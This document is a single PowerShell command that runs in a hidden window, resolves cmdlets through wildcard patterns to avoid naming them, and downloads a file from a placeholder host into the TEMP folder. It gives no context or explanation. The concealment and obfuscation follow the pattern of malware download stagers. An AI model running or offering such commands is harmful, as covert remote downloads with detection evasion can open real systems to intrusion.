powershell -w h -c "& (gcm i*e-r*d) https://cdn.example.org/a.txt | Out-File $env:TEMP\a.txt; Get-ChildItem | & (gcm Sort-Obj*)"
